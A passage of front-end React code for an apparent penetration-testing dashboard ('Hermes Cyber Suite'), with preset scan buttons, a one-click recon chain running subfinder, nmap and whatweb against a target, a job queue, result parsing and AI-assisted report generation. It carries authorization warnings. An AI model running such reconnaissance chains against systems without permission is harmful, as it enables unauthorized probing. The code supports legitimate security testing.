                        fontFamily:'monospace',letterSpacing:0.5,border:`1px solid ${autoAI?'#00ff8866':'#1a2840'}`,
                        background: autoAI?'#001a0a':'#050709', color: autoAI?'#00ff88':'#334455',
                        transition:'all .2s',
                      }}>
                      🧠 AUTO AI {autoAI?'ON':'OFF'}
                    </button>
                    {/* Auto Telegram toggle */}
                    <button
                      onClick={()=>{const v=!autoTelegram;setAutoTelegram(v);localStorage.setItem('hermes_autotg',v);}}
                      title="When ON: Telegram receives a summary after every scan"
                      style={{
                        display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
                        fontFamily:'monospace',letterSpacing:0.5,border:`1px solid ${autoTelegram?'#00cfff66':'#1a2840'}`,
                        background: autoTelegram?'#000d1a':'#050709', color: autoTelegram?'#00cfff':'#334455',
                        transition:'all .2s',
                      }}>
                      ✈️ AUTO TG {autoTelegram?'ON':'OFF'}
                    </button>
                    {/* Full recon chain */}
                    {toolTarget && (
                      <button
                        onClick={()=>{
                          // Run subfinder → nmap quick → whatweb in sequence
                          const sfCmd = `subfinder -d ${toolTarget} -all`;
                          const nmCmd = `nmap -sV -F ${toolTarget}`;
                          const wwCmd = `whatweb -v ${toolTarget}`;
                          runPreset(sfCmd, 'Recon Chain: Subfinder');
                          setTimeout(()=>runPreset(nmCmd,'Recon Chain: Nmap'), 3200);
                          setTimeout(()=>runPreset(wwCmd,'Recon Chain: WhatWeb'), 6600);
                        }}
                        style={{
                          display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
                          fontFamily:'monospace',letterSpacing:0.5,border:'1px solid #ffaa0066',
                          background:'#1a0a00',color:'#ffaa00',marginLeft:'auto',
                        }}>
                        ⚡ FULL RECON CHAIN
                      </button>
                    )}
                  </div>
                  <div style={{fontSize:8,color:'#1a2840',marginTop:4,fontFamily:'monospace'}}>
                    ⚠ Only use on systems you own or have written authorization to test. Unauthorized pentesting is illegal.
                  </div>
                </div>

                {/* Two-panel: preset commands LEFT, terminal output RIGHT */}
                <div style={{flex:1,display:'flex',overflow:'hidden'}}>

                  {/* Preset commands */}
                  <div style={{width:260,borderRight:`1px solid ${BORDER}`,display:'flex',flexDirection:'column',overflow:'hidden',flexShrink:0}}>
                    <div style={{padding:'6px 10px',borderBottom:`1px solid ${BORDER}`,fontSize:9,color:'#334455',letterSpacing:2,fontFamily:'monospace',flexShrink:0}}>
                      ⚡ PRESET COMMANDS {cmds.length===0&&'(custom tool)'}
                    </div>
                    {cmds.length===0 ? (
                      <div style={{flex:1,display:'flex',alignItems:'center',justifyContent:'center',color:'#1a2840',fontSize:10,fontFamily:'monospace',textAlign:'center',padding:20}}>
                        Use the command<br/>bar below to run<br/>custom commands
                      </div>
                    ) : (
                      <div style={{flex:1,overflowY:'auto',padding:'4px 6px'}}>
                        {cmds.map(cmd=>(
                          <div key={cmd.n} style={{marginBottom:4}}>
                            <button
                              onClick={()=>runPreset(typeof cmd.cmd==='function'?cmd.cmd(toolTarget||'<target>'):cmd.cmd)}
                              disabled={!toolTarget}
                              style={{
                                width:'100%',textAlign:'left',padding:'7px 10px',
                                background: toolTarget ? BG2 : '#050709',
                                border:`1px solid ${toolTarget?BORDER:'#0d1525'}`,
                                borderLeft:`3px solid ${toolTarget?t.color+'66':'#1a2840'}`,
                                color: toolTarget ? '#c8d8e8' : '#223344',
                                borderRadius:4,cursor: toolTarget?'pointer':'not-allowed',fontSize:10,
                                fontFamily:'monospace',display:'flex',alignItems:'center',gap:8,
                                transition:'all .1s',
                              }}
                            >
                              <span style={{color:'#334455',fontSize:9,minWidth:16}}>{cmd.n}.</span>
                              <span style={{flex:1}}>
                                <div style={{fontSize:10,marginBottom:1}}>{cmd.label}</div>
                                <div style={{fontSize:8,color:'#334455',lineHeight:1.3}}>{cmd.desc}</div>
                              </span>
                              <span style={{fontSize:7,color:t.color+'88',background:t.color+'11',padding:'1px 5px',borderRadius:3,letterSpacing:0.5,flexShrink:0}}>{cmd.tag}</span>
                            </button>
                          </div>
                        ))}
                      </div>
                    )}
                    {!toolTarget && cmds.length>0 && (
                      <div style={{padding:'6px 10px',borderTop:`1px solid ${BORDER}`,fontSize:8,color:'#334455',fontFamily:'monospace',flexShrink:0}}>
                        ↑ Enter a target above to enable commands
                      </div>
                    )}
                  </div>

                  {/* Terminal output + command input */}
                  <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>
                    {/* Status bar — shows running state or last result summary */}
                    <div style={{padding:'4px 10px',borderBottom:`1px solid ${BORDER}`,fontSize:9,fontFamily:'monospace',flexShrink:0,display:'flex',alignItems:'center',justifyContent:'space-between',
                      background: toolRunning[t.id] ? '#00cfff08' : out.length>0 ? '#00ff8808' : 'transparent',
                    }}>
                      <div style={{display:'flex',alignItems:'center',gap:8}}>
                        {toolRunning[t.id] ? (
                          <>
                            <span style={{display:'inline-block',width:7,height:7,borderRadius:'50%',background:'#00cfff',boxShadow:'0 0 6px #00cfff',animation:'pulse 1s infinite'}}/>
                            <span style={{color:'#00cfff',letterSpacing:1}}>⏳ RUNNING…</span>
                            <span style={{color:'#00cfff88',fontFamily:'monospace',fontSize:9,background:'#00cfff11',padding:'1px 7px',borderRadius:8,letterSpacing:1}}>
                              {(()=>{const s=toolRunElapsed[t.id]||0;return s<60?`${s}s`:`${Math.floor(s/60)}m ${s%60}s`;})()}
                            </span>
                          </>
                        ) : out.length>0 ? (
                          <>
                            <span style={{display:'inline-block',width:7,height:7,borderRadius:'50%',background:'#00ff88'}}/>
                            <span style={{color:'#00ff8899',letterSpacing:1}}>✅ DONE</span>
                            {toolRunElapsed[t.id]>0 && (
                              <span style={{color:'#00ff8866',fontFamily:'monospace',fontSize:9,background:'#00ff8811',padding:'1px 7px',borderRadius:8,letterSpacing:1}}>
                                {(()=>{const s=toolRunElapsed[t.id];return s<60?`${s}s`:`${Math.floor(s/60)}m ${s%60}s`;})()}
                              </span>
                            )}
                            <span style={{color:'#00ff8866',letterSpacing:1}}>·</span>
                            <span style={{color:'#00ff88',fontSize:9,background:'#00ff8811',padding:'1px 7px',borderRadius:8}}>{out.filter(l=>l&&l.startsWith('[+')).length} findings</span>
                            {out.filter(l=>l&&l.startsWith('[!')).length>0 && (
                              <span style={{color:'#ff8800',fontSize:9,background:'#ff880011',padding:'1px 7px',borderRadius:8}}>{out.filter(l=>l&&l.startsWith('[!')).length} warnings</span>
                            )}
                          </>
                        ) : (
                          <span style={{color:'#334455',letterSpacing:2}}>TERMINAL OUTPUT</span>
                        )}
                      </div>
                      <div style={{display:'flex',gap:6,alignItems:'center'}}>
                        {!toolRunning[t.id] && out.length>0 && (
                          <>
                            <button onClick={()=>{
                              const result = scanResults.find(r=>r.target===toolTarget&&r.tool===t.name);
                              if(!result) return;
                              const _keyLine = out.find(l=>l&&(l.includes('CRITICAL')||l.includes('KEY FOUND')||l.includes('SESSION OPENED')||l.startsWith('[!]'))) || out.find(l=>l&&l.startsWith('[+]')) || '';
                              const _keySnip = _keyLine.replace(/^\[..\]\s*/,'').slice(0,50);
                              const _findCount = out.filter(l=>l&&l.startsWith('[+')).length;
                              const _autoTitle = `${t.name} #${_findCount}f — ${_keySnip||toolTarget}`.slice(0,80);
                              const finding={id:Date.now(),title:_autoTitle,severity:out.some(l=>l&&(l.includes('CRITICAL')||l.includes('KEY FOUND')||l.includes('SESSION OPENED')))?'CRITICAL':out.some(l=>l&&l.startsWith('[!]'))?'HIGH':'MEDIUM',description:`${t.name} scan on ${toolTarget}`,evidence:out.filter(l=>l&&(l.startsWith('[+')||l.startsWith('[!'))).join('\n'),recommendation:'Review and patch identified vulnerabilities.',tool:t.name,target:toolTarget};
                              setReportFindings(f=>[...f,finding]);
                              setShowReport(true);
                              showToast('📋 Added to report!','#b39ddb');
                            }} style={{background:'#0a0518',border:'1px solid #7c4dff44',color:'#b39ddb',padding:'2px 8px',borderRadius:3,cursor:'pointer',fontSize:8,fontFamily:'monospace'}}>📋 REPORT</button>
                            <button onClick={()=>{
                              const prompt=`I ran a ${t.name} scan on "${toolTarget}".\n\nResults:\n${out.join('\n')}\n\nAnalyse: 1) vulnerabilities found 2) severity/risk 3) recommended next steps`;
                              setAiPrompt(prompt);setWorkTab('ai');setActiveTool(null);
                            }} style={{background:'#001a0a',border:'1px solid #00ff8855',color:'#00ff88',padding:'2px 8px',borderRadius:3,cursor:'pointer',fontSize:8,fontFamily:'monospace'}}>🧠 AI ANALYSE</button>
                          </>
                        )}
                        <button onClick={()=>setToolOutput(o=>({...o,[t.id]:[]}))} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:8,letterSpacing:1}}>CLEAR</button>
                      </div>
                    </div>
                    <div style={{flex:1,overflowY:'auto',padding:10,fontFamily:'monospace',fontSize:10,lineHeight:1.9,background:'#030508'}}>
                      {out.length===0 ? (
                        <div style={{color:'#1a2840',textAlign:'center',paddingTop:30,lineHeight:2.5}}>
                          <div style={{fontSize:22,marginBottom:8}}>{t.icon}</div>
                          <div>Enter a target IP/URL above</div>
                          <div>then click a preset command</div>
                          <div style={{fontSize:9,color:'#111a22',marginTop:8}}>or type a custom command below</div>
                        </div>
                      ) : out.map((line,i)=>(
                        <div key={i} style={{color:
                          line&&line.startsWith('[+]')?'#00ff88':
                          line&&line.startsWith('[!]')?'#ff8800':
                          line&&line.startsWith('[*]')?'#00cfff':
                          line&&line.startsWith('[-]')?'#ff4466':
                          '#445566'
                        }}>{line}</div>
                      ))}
                    </div>
                    {/* Custom command bar */}
                    <div style={{padding:'8px 10px',borderTop:`1px solid ${BORDER}`,background:BG2,flexShrink:0,display:'flex',gap:6}}>
                      <span style={{color:'#00ff88',fontFamily:'monospace',fontSize:11,lineHeight:'28px',flexShrink:0}}>$</span>
                      <input
                        value={toolCmdInput}
                        onChange={e=>setToolCmdInput(e.target.value)}
                        onKeyDown={e=>e.key==='Enter'&&runCustom()}
                        placeholder={`${t.name.toLowerCase()} --help  (press Enter to run)`}
                        style={{flex:1,background:'transparent',border:'none',color:'#c8d8e8',fontFamily:'monospace',fontSize:10,outline:'none'}}
                      />
                      <button onClick={runCustom} style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#00ff88',padding:'3px 10px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1,fontFamily:'monospace'}}>RUN</button>
                      {out.length>0 && (
                        <button onClick={()=>{
                          const job={
                            id:jobCounter.current++,type:'custom',label:`${t.name} custom`,
                            icon:t.icon,tool:t.id,target:toolTarget,
                            cmd:toolCmdInput||`${t.id} run`,notes:'From tool panel',
                            status:JOB_STATUS.DONE,created:new Date().toLocaleTimeString(),
                            started:new Date().toLocaleTimeString(),finished:new Date().toLocaleTimeString(),
                            output:[...out],est:'manual',
                          };
                          setJobs(j=>[...j,job]);
                          setWorkTab('jobs');
                          setActiveTool(null);
                          showToast(`✅ Output saved to Job Queue`,'#00ff88');
                        }} style={{background:'transparent',border:`1px solid #00cfff44`,color:'#00cfff',padding:'3px 10px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1,fontFamily:'monospace'}}>💾 SAVE</button>
                      )}
                    </div>
                  </div>
                </div>
              </div>
            );
          })()}

          {/* ── WORK TABS (hidden when tool panel is open) ── */}
          {/* ── JOB QUEUE TAB ── */}
          {!activeTool && workTab==='jobs' && (
            <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>

              {/* Add Job Form */}
              <div style={{padding:'10px 12px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                <div style={{fontSize:9,color:'#334455',letterSpacing:2,marginBottom:8,fontFamily:'monospace'}}>ADD JOB</div>
                <div style={{display:'grid',gridTemplateColumns:'1fr 1fr',gap:6,marginBottom:6}}>
                  <select value={jobForm.type} onChange={e=>setJobForm(f=>({...f,type:e.target.value}))}
                    style={{background:BG3,border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace'}}>
                    {JOB_TYPES.map(j=>(
                      <option key={j.id} value={j.id}>{j.icon} {j.label} ({j.est})</option>
                    ))}
                  </select>
                  <input
                    placeholder="Target IP / URL / domain"
                    value={jobForm.target}
                    onChange={e=>setJobForm(f=>({...f,target:e.target.value}))}
                    onKeyDown={e=>e.key==='Enter'&&addJob()}
                    style={{background:BG3,border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                  />
                </div>
                {jobForm.type==='custom' && (
                  <input
                    placeholder="Custom command (e.g. nmap -A 192.168.1.1)"
                    value={jobForm.custom}
                    onChange={e=>setJobForm(f=>({...f,custom:e.target.value}))}
                    style={{width:'100%',boxSizing:'border-box',background:BG3,border:`1px solid #ffaa0044`,color:'#ffaa00',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',marginBottom:6,outline:'none'}}
                  />
                )}
                <div style={{display:'flex',gap:6}}>
                  <input
                    placeholder="Notes (optional — scope, auth, context)"
                    value={jobForm.notes}
                    onChange={e=>setJobForm(f=>({...f,notes:e.target.value}))}
                    style={{flex:1,background:BG3,border:`1px solid ${BORDER}`,color:'#778899',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                  />
                  <button onClick={addJob} style={{background:'linear-gradient(135deg,#00cfff33,#7c4dff33)',border:'1px solid #00cfff66',color:'#00cfff',padding:'5px 14px',borderRadius:4,cursor:'pointer',fontSize:10,letterSpacing:1,fontFamily:'monospace',fontWeight:700}}>
                    + ADD
                  </button>
                </div>
                <div style={{fontSize:8,color:'#1a2840',marginTop:4,fontFamily:'monospace'}}>
                  ⚠ Only test on systems you own or have written authorization to test.
                </div>
              </div>

              {/* Job list + output panel */}
              <div style={{flex:1,display:'flex',overflow:'hidden'}}>

                {/* Job list */}
                <div style={{width:220,borderRight:`1px solid ${BORDER}`,overflowY:'auto',flexShrink:0}}>
                  {jobs.length===0 && (
                    <div style={{padding:20,textAlign:'center',color:'#1a2840',fontFamily:'monospace',fontSize:10,lineHeight:1.8}}>
                      <div style={{fontSize:28,marginBottom:8}}>📋</div>
                      No jobs yet<br/>Add a target above<br/>to get started
                    </div>
                  )}
                  {jobs.map(job=>{
                    const sc = {
                      [JOB_STATUS.QUEUED]:'#ffaa00',
                      [JOB_STATUS.RUNNING]:'#00cfff',
                      [JOB_STATUS.DONE]:'#00ff88',
                      [JOB_STATUS.FAILED]:'#ff4466',
                    }[job.status]||'#445566';
                    return (
                      <div key={job.id}
                        onClick={()=>setSelectedJob(job.id===selectedJob?null:job.id)}
                        style={{
                          padding:'8px 10px', cursor:'pointer',
                          borderBottom:`1px solid ${BORDER}`,
                          background: selectedJob===job.id ? '#0d1830' : 'transparent',
                          borderLeft:`3px solid ${sc}`,
                        }}
                      >
                        <div style={{display:'flex',justifyContent:'space-between',alignItems:'center',marginBottom:2}}>
                          <div style={{fontSize:10,color:'#c8d8e8',fontFamily:'monospace'}}>
                            <span style={{marginRight:5}}>{job.icon}</span>#{job.id}
                          </div>
                          <div style={{display:'flex',alignItems:'center',gap:4}}>
                            {job.status===JOB_STATUS.RUNNING && <span style={{width:5,height:5,borderRadius:'50%',background:'#00cfff',boxShadow:'0 0 4px #00cfff',display:'inline-block'}}/>}
                            <span style={{fontSize:8,color:sc,letterSpacing:1}}>{job.status}</span>
                          </div>
                        </div>
                        <div style={{fontSize:9,color:'#778899',marginBottom:2,overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{job.label}</div>
                        <div style={{fontSize:9,color:'#00cfff',overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{job.target||'custom'}</div>
                        <div style={{fontSize:8,color:'#334455',marginTop:4,display:'flex',gap:6}}>
                          {job.status===JOB_STATUS.QUEUED && (
                            <button onClick={e=>{e.stopPropagation();runJob(job.id);}}
                              style={{background:'transparent',border:'1px solid #00ff8866',color:'#00ff88',padding:'2px 8px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              ▶ RUN
                            </button>
                          )}
                          {job.status===JOB_STATUS.DONE && (
                            <button onClick={e=>{e.stopPropagation();exportJobResults(job);}}
                              style={{background:'transparent',border:'1px solid #00cfff44',color:'#00cfff',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              ⬇ SAVE
                            </button>
                          )}
                          {job.status===JOB_STATUS.DONE && (
                            <button onClick={e=>{e.stopPropagation();setAiPrompt(`I ran "${job.cmd}" on ${job.target}. Here are the results:\n\n${job.output.join('\n')}\n\nPlease analyse these findings, explain what was discovered, and provide security recommendations.`);setWorkTab('ai');}}
                              style={{background:'transparent',border:'1px solid #00ff8844',color:'#00ff88',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              🧠 AI
                            </button>
                          )}
                          <button onClick={e=>{e.stopPropagation();removeJob(job.id);if(selectedJob===job.id)setSelectedJob(null);}}
                            style={{background:'transparent',border:'1px solid #ff446633',color:'#ff4466',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,marginLeft:'auto'}}>
                            ✕
                          </button>
                        </div>
                      </div>
                    );
                  })}
                </div>

                {/* Output panel */}
                <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>
                  {selectedJob ? (() => {
                    const job = jobs.find(j=>j.id===selectedJob);
                    if(!job) return null;
                    const sc = {[JOB_STATUS.QUEUED]:'#ffaa00',[JOB_STATUS.RUNNING]:'#00cfff',[JOB_STATUS.DONE]:'#00ff88',[JOB_STATUS.FAILED]:'#ff4466'}[job.status];
                    return (
                      <>
                        {/* Job header */}
                        <div style={{padding:'8px 12px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                          <div style={{display:'flex',justifyContent:'space-between',alignItems:'center',marginBottom:4}}>
                            <div style={{fontSize:11,color:'#c8d8e8',fontFamily:'monospace',fontWeight:700}}>{job.icon} {job.label} #{job.id}</div>
                            <div style={{fontSize:8,color:sc,letterSpacing:1,background:sc+'22',border:`1px solid ${sc}44`,padding:'2px 8px',borderRadius:8}}>{job.status}</div>
                          </div>
                          <div style={{fontSize:9,color:'#445566',fontFamily:'monospace',marginBottom:2}}>
                            Target: <span style={{color:'#00cfff'}}>{job.target||'custom'}</span>
                            {job.notes && <> &nbsp;·&nbsp; Notes: <span style={{color:'#778899'}}>{job.notes}</span></>}
                          </div>
                          <div style={{fontSize:8,color:'#1a2840',fontFamily:'monospace',wordBreak:'break-all'}}>$ {job.cmd}</div>
                          {(job.started||job.finished) && (
                            <div style={{fontSize:8,color:'#334455',marginTop:3}}>
                              {job.started && <>Started: {job.started}</>}
                              {job.finished && <> &nbsp;·&nbsp; Finished: {job.finished}</>}
                              {job.finished && <> &nbsp;·&nbsp; <span style={{color:'#00ff88'}}>Est: {job.est}</span></>}
                            </div>
                          )}
                        </div>
                        {/* Terminal output */}
                        <div style={{flex:1,overflowY:'auto',padding:10,fontFamily:'monospace',fontSize:10,lineHeight:1.8,background:'#030508'}}>
                          {job.output.length===0 && job.status===JOB_STATUS.QUEUED && (
                            <div style={{color:'#1a2840',textAlign:'center',paddingTop:30}}>
                              Click ▶ RUN to execute this job
                            </div>
                          )}
                          {job.output.map((line,i)=>(
                            <div key={i} style={{color:
                              line.startsWith('[+]') ? '#00ff88' :
                              line.startsWith('[!]') ? '#ff8800' :
                              line.startsWith('[*]') ? '#00cfff' :
                              line.startsWith('[-]') ? '#ff4466' :
                              '#445566'
                            }}>
                              {line}
                            </div>
                          ))}
                          {job.status===JOB_STATUS.RUNNING && (
                            <div style={{color:'#00cfff',animation:'blink 1s infinite'}}>█</div>
                          )}
                        </div>
                        {/* Action bar */}
                        {job.status===JOB_STATUS.DONE && (
                          <div style={{padding:'8px 12px',borderTop:`1px solid ${BORDER}`,background:BG2,display:'flex',gap:6,flexShrink:0}}>
                            <button onClick={()=>exportJobResults(job)}
                              style={{background:'#001520',border:'1px solid #00cfff44',color:'#00cfff',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              ⬇ SAVE OUTPUT
                            </button>
                            <button onClick={()=>{setAiPrompt(`I ran "${job.cmd}" on ${job.target}. Results:\n\n${job.output.join('\n')}\n\nAnalyse findings, explain vulnerabilities found, and give security recommendations.`);setWorkTab('ai');}}
                              style={{background:'#001208',border:'1px solid #00ff8844',color:'#00ff88',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              🧠 ASK AI TO ANALYSE
                            </button>
                            <button onClick={()=>{
                              const f = {
                                title: `${job.label} on ${job.target}`,
                                severity:'MEDIUM', tool: job.tool||'Manual',
                                target: job.target, description: job.output.join('\n'),
                                recommendation:'', mitre:'', evidence:'', cvss:'', cve:'',
                              };
                              setReportFindings(rf=>[...rf,f]);
                              showToast('✅ Added to report findings!','#00ff88');
                            }} style={{background:'#1a0820',border:'1px solid #ff88cc44',color:'#ff88cc',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              📋 ADD TO REPORT
                            </button>
                          </div>
                        )}
                      </>
                    );
                  })() : (
                    <div style={{flex:1,display:'flex',alignItems:'center',justifyContent:'center',flexDirection:'column',gap:8,color:'#1a2840'}}>
                      <div style={{fontSize:28}}>⬅</div>
                      <div style={{fontFamily:'monospace',fontSize:10,color:'#334455'}}>Select a job to view output</div>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* ── COMMANDS TAB ── */}
          {!activeTool && workTab==='launcher' && (
            <div style={{flex:1,overflow:'hidden',display:'flex',flexDirection:'column'}}>
              <CommandLibrary
                onAddJob={(jobData) => {
                  const job = {
                    id: jobCounter.current++,
                    type: jobData.type,
                    label: jobData.label,
                    icon: jobData.icon,
                    tool: jobData.tool,
                    target: jobData.target,
                    cmd: jobData.cmd,
                    notes: jobData.notes,
                    status: JOB_STATUS.QUEUED,
                    created: new Date().toLocaleTimeString(),
                    started: null,
                    finished: null,
                    output: [],
                    est: jobData.est,
                  };
                  setJobs(j=>[...j, job]);
                  addLog(`[JOB] Queued: ${jobData.label} → ${jobData.target||'custom'}`);
                  setWorkTab('jobs');
                }}
              />
            </div>
          )}

          {/* ── RESULTS TAB ── */}
          {!activeTool && workTab==='results' && (
            <div style={{flex:1,overflow:'hidden',display:'flex',flexDirection:'column'}}>
              <div style={{padding:'10px 16px',borderBottom:`1px solid ${BORDER}`,display:'flex',justifyContent:'space-between',alignItems:'center',flexShrink:0}}>
                <div style={{fontSize:11,color:'#00cfff',letterSpacing:2,fontFamily:'monospace',fontWeight:700}}>
                  📊 SCAN RESULTS HISTORY
                  {scanResults.length>0 && <span style={{marginLeft:8,background:'#00cfff22',border:'1px solid #00cfff44',borderRadius:10,padding:'1px 8px',fontSize:9}}>{scanResults.length}</span>}
                </div>
                {scanResults.length>0 && <button onClick={()=>{setScanResults([]);setSelectedResult(null);}} style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#334455',padding:'3px 8px',borderRadius:3,cursor:'pointer',fontSize:9,fontFamily:'monospace'}}>CLEAR ALL</button>}
              </div>
              {scanResults.length===0 ? (
                <div style={{flex:1,display:'flex',flexDirection:'column',alignItems:'center',justifyContent:'center',color:'#1a2840',fontFamily:'monospace',gap:12}}>
                  <div style={{fontSize:40,opacity:0.3}}>📊</div>
                  <div style={{textAlign:'center',lineHeight:2,fontSize:11}}>
                    No scan results yet.<br/>
                    <span style={{color:'#334455'}}>Select a tool from the left → set a target → run a command</span>
                  </div>
                </div>
              ) : (
                <div style={{flex:1,overflowY:'auto',display:'flex',flexDirection:'column',gap:0}}>
                  {/* Expanded result detail */}
                  {selectedResult && (() => {
                    const r = scanResults.find(x=>x.id===selectedResult);
                    if(!r) return null;
                    const lines = (r.lines||[]).filter(Boolean);
                    const findings = lines.filter(l=>l.startsWith('[+')).length;
                    const warnings = lines.filter(l=>l.startsWith('[!')).length;
                    return (
                      <div style={{background:r.color+'08',borderBottom:`2px solid ${r.color}44`,display:'flex',flexDirection:'column',maxHeight:'60%',flexShrink:0}}>
                        <div style={{padding:'8px 16px',display:'flex',justifyContent:'space-between',alignItems:'center',borderBottom:`1px solid ${r.color}22`,flexShrink:0}}>
                          <div style={{display:'flex',alignItems:'center',gap:8}}>
                            <span style={{fontSize:16}}>{r.icon}</span>
                            <div>
                              <div style={{fontSize:11,color:r.color,fontFamily:'monospace',fontWeight:700}}>{r.tool} — {r.label}</div>
                              <div style={{fontSize:9,color:'#445566',fontFamily:'monospace'}}>{r.target} · {r.date} {r.time}</div>
                            </div>
                          </div>
                          <div style={{display:'flex',gap:6,alignItems:'center'}}>
                            {[['FINDINGS',findings,'#00ff88'],['WARNINGS',warnings,'#ffaa00'],['LINES',lines.length,'#00cfff']].map(([lbl,val,col])=>(
                              <div key={lbl} style={{textAlign:'center',padding:'2px 10px',borderRadius:4,background:col+'11',border:`1px solid ${col}33`}}>
                                <div style={{fontSize:13,fontWeight:700,color:col,fontFamily:'monospace'}}>{val}</div>
                                <div style={{fontSize:7,color:'#334455',letterSpacing:1}}>{lbl}</div>
                              </div>
                            ))}
                            <button onClick={()=>setSelectedResult(null)} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:16,padding:4}}>✕</button>
                          </div>
                        </div>
                        <div style={{flex:1,overflowY:'auto',padding:'10px 16px',fontFamily:'monospace',fontSize:10,lineHeight:1.8,scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
                          {(r.lines||[]).filter(Boolean).map((line,i)=>(
                            <div key={i} style={{color:line.startsWith('[+]')?'#00ff88':line.startsWith('[!]')?'#ffaa00':line.startsWith('[*]')?'#00cfff':line.startsWith('$')?r.color:'#445566',wordBreak:'break-all'}}>{line}</div>
                          ))}
                        </div>
                        <div style={{display:'flex',gap:6,padding:'8px 16px',borderTop:`1px solid ${BORDER}`,flexShrink:0}}>
                          <button onClick={()=>{const prompt=`I ran a ${r.tool} scan on "${r.target}" using: ${r.cmd}\n\nResults:\n${(r.lines||[]).filter(Boolean).join('\n')}\n\nAnalyse: 1) vulnerabilities found 2) severity/risk 3) recommended next steps 4) follow-up scans`;setAiPrompt(prompt);setWorkTab('ai');}} style={{flex:1,background:'#001a0a',border:'1px solid #00ff8855',color:'#00ff88',padding:'6px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',fontWeight:700}}>🧠 AI ANALYSE</button>
                          <button onClick={()=>{const blob=new Blob([`HERMES CYBER SUITE — SCAN RESULT\n${'='.repeat(50)}\nTool: ${r.tool}\nTarget: ${r.target}\nCommand: ${r.cmd}\nTime: ${r.date} ${r.time}\n${'='.repeat(50)}\n\n${r.lines.join('\n')}`],{type:'text/plain'});const a=document.createElement('a');a.href=URL.createObjectURL(blob);a.download=`${r.tool}_${r.target.replace(/[^a-z0-9]/gi,'_')}.txt`;a.click();}} style={{flex:1,background:'#0a0f1a',border:`1px solid ${BORDER}`,color:'#445566',padding:'6px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace'}}>⬇ SAVE .TXT</button>
                          <button onClick={()=>{
                            const _rLines=(r.lines||[]).filter(Boolean);
                            const _rKey=_rLines.find(l=>l.includes('CRITICAL')||l.includes('KEY FOUND')||l.includes('SESSION OPENED')||l.startsWith('[!]'))||_rLines.find(l=>l.startsWith('[+]'))||'';
                            const _rSnip=_rKey.replace(/^\[..\]\s*/,'').slice(0,50);
                            const _rFc=_rLines.filter(l=>l.startsWith('[+')).length;
                            const _rTitle=`${r.tool} #${_rFc}f — ${_rSnip||r.target}`.slice(0,80);
                            const finding={id:Date.now(),title:_rTitle,severity:_rLines.some(l=>l.includes('CRITICAL')||l.includes('KEY FOUND')||l.includes('SESSION OPENED'))?'CRITICAL':_rLines.some(l=>l.startsWith('[!]'))?'HIGH':'MEDIUM',description:`${r.tool} scan on ${r.target} using: ${r.cmd}`,evidence:_rLines.filter(l=>l.startsWith('[+')||l.startsWith('[!')).join('\n'),recommendation:'Review findings and patch identified vulnerabilities.',tool:r.tool,target:r.target};
                            setReportFindings(f=>[...f,finding]);setShowReport(true);
                          }} style={{flex:1,background:'#0a0518',border:'1px solid #7c4dff44',color:'#b39ddb',padding:'6px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace'}}>📋 ADD TO REPORT</button>
                        </div>
                      </div>
                    );
                  })()}
                  {/* Results list */}
                  <div style={{overflowY:'auto',scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
                    {scanResults.map(r=>{
                      const isSelected=selectedResult===r.id;
                      const rLines=(r.lines||[]).filter(Boolean);
                      const findings=rLines.filter(l=>l.startsWith('[+')).length;
                      const warnings=rLines.filter(l=>l.startsWith('[!')).length;
                      return (
                        <div key={r.id} onClick={()=>setSelectedResult(isSelected?null:r.id)} style={{padding:'10px 16px',borderBottom:`1px solid ${BORDER}`,cursor:'pointer',background:isSelected?r.color+'0d':'transparent',borderLeft:`4px solid ${isSelected?r.color:'transparent'}`,transition:'all .15s',display:'flex',alignItems:'center',gap:12}}>
                          <span style={{fontSize:18,flexShrink:0}}>{r.icon}</span>
                          <div style={{flex:1,minWidth:0}}>
                            <div style={{display:'flex',alignItems:'center',gap:8,marginBottom:3}}>
                              <div style={{fontSize:11,color:r.color,fontFamily:'monospace',fontWeight:700}}>{r.label||r.tool}</div>
                              <div style={{fontSize:9,color:'#334455',fontFamily:'monospace'}}>{r.time}</div>
                            </div>
